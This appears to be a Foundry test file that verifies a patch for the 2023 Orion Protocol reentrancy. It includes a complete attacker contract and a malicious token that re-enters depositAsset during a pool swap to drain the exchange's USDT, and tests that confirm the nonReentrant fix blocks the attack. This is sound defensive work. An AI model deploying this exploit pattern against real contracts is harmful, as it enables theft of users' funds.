// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.17;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Orion Protocol (Feb 2023) reentrancy.
//
// The fix (patch/fix.diff): Exchange.depositAsset() gets the `nonReentrant` modifier
// that swapThroughOrionPool() and withdraw() already use. The patched runtime in
// patch/runtime/<address>.hex is the patched verified source (patch/src/...) compiled
// with the on-chain implementation's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode. It is etched over the Exchange implementation the proxy
// delegatecalls into.
//
// Run offline: _shared/run_poc.sh 2023-02-Orion_exp --match-path test/Orion_patch.sol -vv

interface IOrionPoolV2Factory {
    function createPair(address tokenA, address tokenB) external;
    function getPair(address tokenA, address tokenB) external view returns (address);
}

interface IOrionExchange {
    function swapThroughOrionPool(
        uint112 amount_spend,
        uint112 amount_receive,
        address[] calldata path,
        bool is_exact_spend
    ) external;
    function depositAsset(address assetAddress, uint112 amount) external;
    function getBalance(address assetAddress, address user) external view returns (int192);
    function withdraw(address assetAddress, uint112 amount) external;
}

IERC20 constant P_USDT = IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7);
IERC20 constant P_USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
IERC20 constant P_WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IOrionExchange constant P_ORION = IOrionExchange(0xb5599f568D3f3e6113B286d010d2BCa40A7745AA);
address constant P_ORION_LOGIC = 0x98a877bb507f19Eb43130B688F522a13885Cf604;
IOrionPoolV2Factory constant P_FACTORY = IOrionPoolV2Factory(0x5FA0060FcfEa35B31F7A5f6025F0fF399b98Edf1);
Uni_Router_V3 constant P_ROUTER_V3 = Uni_Router_V3(0xE592427A0AEce92De3Edee1F18E0157C05861564);
Uni_Pair_V2 constant P_FLASH_PAIR = Uni_Pair_V2(0x0d4a11d5EEaaC28EC3F61d100daF4d40471f1852);

/// The DeFiHackLabs attack from test/Orion_exp.sol (testExploit + uniswapV2Call +
/// deposit), moved into its own contract so it can run against both versions.
contract OrionAttacker {
    uint256 flashAmount;
    IERC20 ATK;

    function run() external {
        ATK = IERC20(address(new PatchATKToken(address(this))));
        addLiquidity();

        address(P_USDT).call(abi.encodeWithSignature("approve(address,uint256)", address(P_ORION), type(uint256).max));
        P_USDC.approve(address(P_ORION), type(uint256).max);
        P_ORION.depositAsset(address(P_USDC), 500_000);

        flashAmount = P_USDT.balanceOf(address(P_ORION));
        P_FLASH_PAIR.swap(0, flashAmount, address(this), new bytes(1));
        USDTToWETH();
    }

    function uniswapV2Call(address, uint256, uint256, bytes calldata) external {
        address[] memory path = new address[](3);
        path[0] = address(P_USDC);
        path[1] = address(ATK);
        path[2] = address(P_USDT);
        P_ORION.swapThroughOrionPool(10_000, 0, path, true);
        P_ORION.withdraw(address(P_USDT), uint112(P_USDT.balanceOf(address(P_ORION)) - 1));
        address(P_USDT).call(
            abi.encodeWithSignature("transfer(address,uint256)", address(P_FLASH_PAIR), flashAmount * 1000 / 997 + 1000)
        );
    }

    function addLiquidity() internal {
        P_FACTORY.createPair(address(ATK), address(P_USDT));
        address pair1 = P_FACTORY.getPair(address(ATK), address(P_USDT));
        P_FACTORY.createPair(address(ATK), address(P_USDC));
        address pair2 = P_FACTORY.getPair(address(ATK), address(P_USDC));
        address(P_USDT).call(abi.encodeWithSignature("transfer(address,uint256)", pair1, 5 * 1e5));
        ATK.transfer(pair1, 50 * 1e18);
        P_USDC.transfer(pair2, 5 * 1e5);
        ATK.transfer(pair2, 50 * 1e18);
        Uni_Pair_V2(pair1).mint(address(this));
        Uni_Pair_V2(pair2).mint(address(this));
    }

    function deposit() external {
        P_ORION.depositAsset(address(P_USDT), uint112(P_USDT.balanceOf(address(this))));
    }

    function USDTToWETH() internal {
        address(P_USDT).call(abi.encodeWithSignature("approve(address,uint256)", address(P_ROUTER_V3), type(uint256).max));
        Uni_Router_V3.ExactInputSingleParams memory params = Uni_Router_V3.ExactInputSingleParams({
            tokenIn: address(P_USDT),
            tokenOut: address(P_WETH),
            fee: 3000,
            recipient: address(this),
            deadline: block.timestamp,
            amountIn: P_USDT.balanceOf(address(this)),
            amountOutMinimum: 0,
            sqrtPriceLimitX96: 0
        });
        P_ROUTER_V3.exactInputSingle(params);
    }
}

/// The malicious token from test/Orion_exp.sol (ATKToken), unchanged apart from its name.
contract PatchATKToken {
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    string public name = "ATKToken";
    string public symbol = "ATK";
    uint8 public decimals = 18;
    address public exp;

    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);

    constructor(address exploiter) {
        balanceOf[msg.sender] += 100 * 1e18;
        totalSupply += 100 * 1e18;
        exp = exploiter;
    }

    function transfer(address recipient, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[recipient] += amount;
        if (P_USDT.balanceOf(exp) > 1e6) {
            exp.call(abi.encodeWithSignature("deposit()"));
        }
        emit Transfer(msg.sender, recipient, amount);
        return true;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }

    function transferFrom(address sender, address recipient, uint256 amount) external returns (bool) {
        allowance[sender][msg.sender] -= amount;
        balanceOf[sender] -= amount;
        balanceOf[recipient] += amount;
        emit Transfer(sender, recipient, amount);
        return true;
    }
}

contract OrionPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x98a877bb507f19eb43130b688f522a13885cf604.hex";
    bytes32 constant SALT = keccak256("orion-patch-attacker");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 16_542_147);
        vm.label(address(P_USDT), "USDT");
        vm.label(address(P_USDC), "USDC");
        vm.label(address(P_ORION), "ORION");
        vm.label(P_ORION_LOGIC, "ORION_LOGIC");
    }

    function _applyPatch() internal {
        vm.etch(P_ORION_LOGIC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (OrionAttacker attacker) {
        attacker = new OrionAttacker{salt: SALT}();
        deal(address(P_USDT), address(attacker), 1e6);
        deal(address(P_USDC), address(attacker), 1e6);
    }

    /// Control: the unpatched exchange is drained (same attack, same fork block).
    function test_vulnerable_exploitDrainsUSDT() public {
        uint256 orionBefore = P_USDT.balanceOf(address(P_ORION));
        OrionAttacker attacker = _newAttacker();
        attacker.run();
        uint256 orionAfter = P_USDT.balanceOf(address(P_ORION));
        emit log_named_decimal_uint("vulnerable: Orion USDT before", orionBefore, 6);
        emit log_named_decimal_uint("vulnerable: Orion USDT after", orionAfter, 6);
        emit log_named_decimal_uint("vulnerable: attacker WETH", P_WETH.balanceOf(address(attacker)), 18);
        assertLe(orionAfter, 1, "vulnerable Orion should be drained of USDT");
        assertGt(P_WETH.balanceOf(address(attacker)), 1600 ether, "attacker should end with >1600 WETH");
    }

    /// The patched exchange: the same attack reverts and Orion keeps its USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 orionBefore = P_USDT.balanceOf(address(P_ORION));
        OrionAttacker attacker = _newAttacker();
        vm.expectRevert(bytes("E1w1"));
        attacker.run();
        uint256 orionAfter = P_USDT.balanceOf(address(P_ORION));
        emit log_named_decimal_uint("patched: Orion USDT before", orionBefore, 6);
        emit log_named_decimal_uint("patched: Orion USDT after", orionAfter, 6);
        assertEq(orionAfter, orionBefore, "Orion keeps its USDT");
        assertEq(P_WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(P_ORION.getBalance(address(P_USDT), address(attacker)), 0, "no USDT credited to the attacker");
    }

    /// The guard is what stops it: a deposit made while a swap holds the mutex is rejected.
    function test_patched_depositDuringSwapReverts() public {
        _applyPatch();
        // ReentrancyGuard's mutex slot (REENTRANCY_MUTEX_POSITION) as set by an in-flight swap.
        vm.store(address(P_ORION), 0xe855346402235fdd185c890e68d2c4ecad599b88587635ee285bce2fda58dacb, bytes32(uint256(1)));
        address alice = makeAddr("alice");
        deal(address(P_USDC), alice, 1_000e6);
        vm.startPrank(alice);
        P_USDC.approve(address(P_ORION), type(uint256).max);
        vm.expectRevert(bytes("REENTRANCY_REENTRANT_CALL"));
        P_ORION.depositAsset(address(P_USDC), 1_000e6);
        vm.stopPrank();
    }

    /// The patch keeps deposits and withdrawals working for honest users.
    function test_patched_depositAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(P_USDC), alice, 1_000e6);
        uint256 orionBefore = P_USDC.balanceOf(address(P_ORION));

        vm.startPrank(alice);
        P_USDC.approve(address(P_ORION), type(uint256).max);
        P_ORION.depositAsset(address(P_USDC), 1_000e6);
        // The ledger stores 8-decimal amounts: 1,000 USDC = 1000e8.
        assertEq(P_ORION.getBalance(address(P_USDC), alice), int192(1_000e8), "deposit credited");
        assertEq(P_USDC.balanceOf(address(P_ORION)), orionBefore + 1_000e6, "exchange received the USDC");

        P_ORION.withdraw(address(P_USDC), 400e6);
        vm.stopPrank();
        assertEq(P_ORION.getBalance(address(P_USDC), alice), int192(600e8), "withdrawal debited");
        assertEq(P_USDC.balanceOf(alice), 400e6, "alice received the USDC");

        // A second deposit works too: the mutex was released after the first call.
        vm.prank(alice);
        P_ORION.depositAsset(address(P_USDC), 400e6);
        assertEq(P_ORION.getBalance(address(P_USDC), alice), int192(1_000e8), "second deposit credited");
    }
}
